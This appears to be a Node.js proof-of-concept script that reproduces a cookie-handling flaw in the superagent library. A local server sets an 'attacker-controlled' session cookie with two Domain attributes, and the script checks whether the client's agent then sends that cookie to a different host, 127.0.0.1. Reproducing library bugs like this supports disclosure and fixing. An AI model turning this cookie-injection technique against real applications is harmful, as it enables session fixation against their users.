import http from "node:http";
import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const request = require("superagent");

const received = [];
const server = http.createServer((req, res) => {
  if (req.headers.host.startsWith("localhost")) {
    res.setHeader(
      "Set-Cookie",
      "session=attacker-controlled; Path=/; Domain=localhost; Domain=127.0.0.1",
    );
    res.end("set");
  } else {
    received.push(req.headers.cookie || "");
    res.end("ok");
  }
});

server.listen(0, "127.0.0.1", async () => {
  const port = server.address().port;
  const agent = request.agent();
  const first = await agent.get(`http://localhost:${port}/`);
  const second = await agent.get(`http://127.0.0.1:${port}/victim`);
  console.log("first status", first.status);
  console.log("second status", second.status);
  console.log("Cookie received by 127.0.0.1:", JSON.stringify(received[0]));
  server.close();
});
